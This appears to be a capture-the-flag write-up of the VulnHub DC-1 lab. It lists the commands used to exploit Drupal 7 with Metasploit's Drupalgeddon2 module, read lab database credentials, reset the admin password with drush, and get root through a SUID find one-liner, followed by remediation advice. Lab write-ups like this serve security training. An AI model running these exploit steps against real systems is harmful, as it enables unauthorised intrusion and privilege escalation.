# DC-1 (VulnHub) — 5-Flag Penetration Testing Report

![Platform](https://img.shields.io/badge/platform-VulnHub-blue)
![Level](https://img.shields.io/badge/level-Beginner-green)
![OS](https://img.shields.io/badge/OS-Linux%20(Debian)-orange)
![Style](https://img.shields.io/badge/methodology-Flag--based-purple)
![Status](https://img.shields.io/badge/status-Rooted-success)

**Target Machine:** DC-1
**Operating System:** Linux (Debian-based)
**Level:** Beginner
**Primary Attack Vector:** Drupal 7 — Drupalgeddon2 (Metasploit module)
**Privilege Escalation:** Misconfigured SUID permission on the `find` binary
**Approach:** Following the 5 flags left on the machine, in order

---

## Table of Contents

1. [Summary](#summary)
2. [Environment](#environment)
3. [Reconnaissance](#1-reconnaissance)
4. [Initial Access via Metasploit](#2-initial-access-via-metasploit)
5. [Flag 1 — First Hint](#3-flag-1--first-hint)
6. [Flag 2 — Database Credentials](#4-flag-2--database-credentials)
7. [Flag 3 — Content Discovery via the Database and Password Reset with Drush](#5-flag-3--content-discovery-via-the-database-and-password-reset-with-drush)
8. [Flag 4 — System Users](#6-flag-4--system-users)
9. [Root Flag — SUID find Exploitation](#7-root-flag--suid-find-exploitation)
10. [Attack Chain — Summary](#attack-chain--summary)
11. [Confirmed Answers](#confirmed-answers)
12. [Impact Assessment](#impact-assessment)
13. [Remediation Recommendations](#remediation-recommendations)
14. [Lessons Learned](#lessons-learned)
15. [Disclaimer](#disclaimer)

---

## Summary

DC-1 is a beginner-level VulnHub machine that encourages a step-by-step progression through a total of **5 flags** placed on the system. Unlike the earlier admin-panel-based RCE approach, this report follows the **ready-made Metasploit Drupalgeddon2 module** for initial access, then proceeds through the filesystem, the database, Drupal content, and system users in turn, ultimately abusing the SUID-enabled `find` command to obtain root.

This report covers:

- Network and service discovery
- Automated initial access via Metasploit
- Flag 1: a hint pointing toward a configuration file
- Flag 2: database credentials obtained from `settings.php`
- Flag 3: content discovery via the MySQL `node` table, and resetting the admin password with `drush`
- Flag 4: inspecting system users via `/etc/passwd`
- Root flag: privilege escalation via the SUID-enabled `find`

> All testing was performed exclusively in an isolated, local lab environment.

> **Note:** The `![...](images/...)` references in this report are placeholders. Create an `images/` folder in your GitHub repository and add your own screenshots under the same file names to activate the images.

---

## Environment

| Component | Value |
|---|---|
| Attacker machine | Kali Linux |
| Target IP | `<TARGET_IP>` (varies by environment) |
| Attacker IP | `<ATTACKER_IP>` |

> Throughout this report, the `<TARGET_IP>` and `<ATTACKER_IP>` placeholders should be replaced with the actual IP addresses from your own lab environment.

---

## 1. Reconnaissance

### 1.1 Automated discovery and Nmap scan

Once the target IP is identified, a comprehensive Nmap scan is run:

```bash
nmap -A -T4 <TARGET_IP>
```

**Key findings:**

- **22/tcp** — SSH service open
- **80/tcp** — HTTP service running **Drupal 7** CMS (`http-generator: Drupal 7`), with CMS version fingerprinting tools such as `droopescan` narrowing the likely release further to the 7.22–7.26 range
- **111/tcp** — rpcbind service open (not used directly on this machine)

![Nmap scan results](images/01-nmap-scan.png)
*Screenshot: Open ports and Drupal 7 identification*

### 1.2 Web directory and file scanning

Directory/file discovery is run against the web server (e.g. with `ffuf` or `gobuster`) to enumerate subdirectories:

```bash
ffuf -u http://<TARGET_IP>/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

This scan reveals typical Drupal directories such as `/misc/`, `/modules/`, `/themes/`, `/scripts/`, `/admin/`, `/node/`, and `/sites/`. The large number of "disallow" entries in `robots.txt` further confirms the CMS identification.

With the target confirmed to be running Drupal 7, the process moves directly into exploit research specific to this version.

---

## 2. Initial Access via Metasploit

A publicly known remote code execution vulnerability specific to Drupal 7, **Drupalgeddon2**, has a ready-made module in the Metasploit Framework:

```bash
msfconsole
search drupal
use exploit/unix/webapp/drupal_drupageddon2
show options
set rhosts <TARGET_IP>
exploit
```

Once the module runs, a reverse connection listener is started on the target, and a **Meterpreter** session opens shortly after.

![Metasploit Meterpreter session](images/02-metasploit-session.png)
*Screenshot: Meterpreter session opened via the Drupalgeddon2 module*

### Shell Stabilization

From within Meterpreter, the process first drops to an OS-level shell, then Python is used to obtain a fully interactive TTY:

```bash
shell
python -c 'import pty; pty.spawn("/bin/bash")'
whoami
# www-data
```

At this point, a shell is obtained as the `www-data` user.

---

## 3. Flag 1 — First Hint

A simple listing in the web root directory directly reveals the first flag:

```bash
ls -la
cat flag1.txt
```

**Flag 1 content:**

```
Every good CMS needs a config file - and so do you.
```

The hint directs the attacker to look for a **configuration file** — like any CMS, Drupal keeps a configuration file holding sensitive information, and the report author will need it next.

---

## 4. Flag 2 — Database Credentials

Following the hint, the Drupal default site configuration directory is visited:

```bash
cd sites/default
cat settings.php
```

The `settings.php` file contains Flag 2 directly in its opening comment block, followed by the database connection details in plain text:

```php
/**
 *
 * flag2
 * Brute force and dictionary attacks aren't the
 * only ways to gain access (and you WILL need access).
 * What can you do with these credentials?
 *
 */

$databases = array (
  'default' =>
  array (
    'default' =>
    array (
      'database' => 'drupaldb',
      'username' => 'dbuser',
      'password' => 'R0ck3t',
      'host' => 'localhost',
      ...
```

- **Database type:** MySQL
- **Database name:** `drupaldb`
- **Username:** `dbuser`
- **Password:** `R0ck3t`

![settings.php contents](images/03-settings-php.png)
*Screenshot: Database credentials visible in the settings.php output*

**Flag 2 content:**

```
flag2
Brute force and dictionary attacks aren't the
only ways to gain access (and you WILL need access).
What can you do with these credentials?
```

This hint points toward using the recovered MySQL credentials as a stepping stone to further access, rather than treating them as the end goal.

---

## 5. Flag 3 — Content Discovery via the Database and Password Reset with Drush

### 5.1 Connecting to MySQL

Using the credentials obtained, a connection is made to the database:

```bash
mysql -u dbuser -p
# Enter R0ck3t when prompted
```

```sql
show databases;
use drupaldb;
show tables;
```

### 5.2 Inspecting the `node` table

Drupal page/content titles are typically stored in the `node` table:

```sql
select * from node;
```

This query lists the titles of published content on the site, including an entry titled **"flag3"**.

![node table query](images/04-mysql-node-table.png)
*Screenshot: The flag3-titled entry visible in the node table*

### 5.3 Resetting the admin password with Drush

Since Flag 3 is a piece of content published on the Drupal web interface, logging into the site as an administrator is required. As database access alone does not reveal the admin password (it is hashed), Drupal's command-line tool **Drush** is used to reset the existing `admin` user's password:

```bash
drush user-password admin --password="admin"
```

This command directly changes the admin user's password in the database to `admin`, regaining access to an existing account without bypassing authentication.

### 5.4 Reading Flag 3 from the web panel

With the new password, login to the Drupal admin panel is performed:

```
Username: admin
Password: admin
```

![Drupal admin login](images/05-drupal-admin-login.png)
*Screenshot: Logging into the admin panel with the reset password*

The page titled **flag3** is opened from the content list.

**Flag 3 content:**

```
Special PERMS will help FIND the passwd - but you'll need
to -exec that command to work out how to get what's in the shadow.
```

![flag3 content](images/06-flag3-content.png)
*Screenshot: Contents and hint of the flag3 page*

This hint gives an important clue for the next step: reaching root requires identifying a binary with **special permissions (SUID)**, using it together with the `-exec` option — and the wording ("passwd", "shadow") points specifically toward the `find` command and the `/etc/shadow` file.

---

## 6. Flag 4 — System Users

Following the hint from Flag 3, system users are inspected first:

```bash
cat /etc/passwd
```

At the end of the output, a line pointing to a directory named **flag4** — distinct from the standard users — stands out. That directory is visited and its contents read:

```bash
cd /home/flag4
ls -la
cat flag4.txt
```

**Flag 4 content:**

```
Can you use this same method to find or access the flag in root?

Probably. But perhaps it's not that easy.  Or maybe it is?
```

This phrasing directly points to the next and final step, again directing the attacker toward root privileges via the `find` command and special (SUID) permissions.

---

## 7. Root Flag — SUID find Exploitation

### 7.1 Scanning for SUID binaries

Combining the hints from Flag 3 and Flag 4, binaries with the SUID bit set are scanned for:

```bash
find / -perm -4000 2>/dev/null
```

The scan reveals an unexpectedly SUID-enabled binary: **`/usr/bin/find`**.

![SUID scan](images/07-suid-find.png)
*Screenshot: Discovery of the SUID-enabled /usr/bin/find*

### 7.2 Verifying the exploitation method with GTFOBins

[GTFOBins](https://gtfobins.github.io/gtfobins/find/) is consulted to check how the `find` command can be exploited in a SUID scenario. Since `sudo` is not available on this machine, the method relying directly on the SUID bit together with `-exec` is used instead:

```bash
find . -exec /bin/sh -p \; -quit
```

After running the command, the shell's identity is verified:

```bash
whoami
# root
```

Root access has been successfully obtained.

![Root shell](images/08-root-shell.png)
*Screenshot: Root shell after the SUID find exploit*

### 7.3 Reading the final flag

```bash
ls -la /root
cat /root/thefinalflag.txt
```

**Final flag content:**

```
Well done!!!!

Hopefully you've enjoyed this and learned some new skills.

You can let me know what you thought of this little journey
by contacting me via Twitter - @DCAU7
```

---

## Attack Chain — Summary

```
Reconnaissance (nmap/ffuf) → Drupal 7 identified
        │
        ▼
Metasploit: Drupalgeddon2 → Meterpreter → www-data shell
        │
        ▼
Flag 1 (web root) → points to a configuration file
        │
        ▼
Flag 2 (settings.php) → MySQL credentials
        │
        ▼
MySQL `node` table → Flag 3 found on the website
        │
        ▼
Admin password reset with Drush → Flag 3 read from the panel
        │
        ▼
Flag 3 hint: SUID + find + /etc/shadow
        │
        ▼
/etc/passwd → Flag 4 directory
        │
        ▼
SUID `/usr/bin/find` exploitation → Root shell → Final flag
```

---

## Confirmed Answers

A quick-reference summary of the exact values and flag contents recovered during this walkthrough:

| # | Question | Answer |
|---|---|---|
| 1 | Drupal version | **Drupal 7** (fingerprinted in the 7.22–7.26 range) |
| 2 | Flag 1 | `Every good CMS needs a config file - and so do you.` |
| 3 | Flag 2 | `flag2` / `Brute force and dictionary attacks aren't the only ways to gain access (and you WILL need access). What can you do with these credentials?` |
| 4 | MySQL username / password | `dbuser` / `R0ck3t` |
| 5 | Flag 3 | `Special PERMS will help FIND the passwd - but you'll need to -exec that command to work out how to get what's in the shadow.` |
| 6 | Flag 4 | `Can you use this same method to find or access the flag in root? Probably. But perhaps it's not that easy. Or maybe it is?` |
| 7 | Final flag (`thefinalflag.txt`) | `Well done!!!! Hopefully you've enjoyed this and learned some new skills. You can let me know what you thought of this little journey by contacting me via Twitter - @DCAU7` |

---

## Impact Assessment

- Unauthenticated remote code execution (Drupalgeddon2)
- Database credentials stored in plain text in a configuration file
- Risk of account takeover without bypassing authentication, via CLI tools such as Drush
- The system user list (`/etc/passwd`) revealing sensitive directory information
- Full system compromise via local privilege escalation

## Remediation Recommendations

- Keep Drupal core and modules up to date, and patch known RCE vulnerabilities (the Drupalgeddon family)
- Store database credentials using environment variables or a secrets manager rather than plain-text files
- Restrict access to administration tools such as `drush` to authorized system administrators only
- Remove unnecessary SUID permissions and audit regularly (`find / -perm -4000`)
- Avoid leaving sensitive directory/file names (e.g. user directories) in a predictable form
- Use a web application firewall (WAF) and perform regular security scanning

## Lessons Learned

- The same machine can be compromised in more than one way, using different tools and methods (manual RCE via the admin panel, or automated RCE via a Metasploit module) — flexibility matters.
- On flag-based machines, each flag usually carries an explicit hint toward the next step; reading hints carefully saves time.
- Database access alone may not be enough; when the password is hashed, CMS-specific tools such as `drush` come into play.
- Misconfigured SUID permissions remain a consistent and reliable privilege escalation vector, regardless of how the initial shell was obtained (via the admin panel or direct shell access).
- Methodology: **Reconnaissance → Automated/Manual Exploitation → Stabilization → Flag Tracking → Local Enumeration → Privilege Escalation**

---

## Disclaimer

This document is intended for educational and portfolio purposes only. The techniques described were applied exclusively against a local, intentionally vulnerable lab machine (VulnHub — DC-1). The methods described here must not be used against systems without authorization.
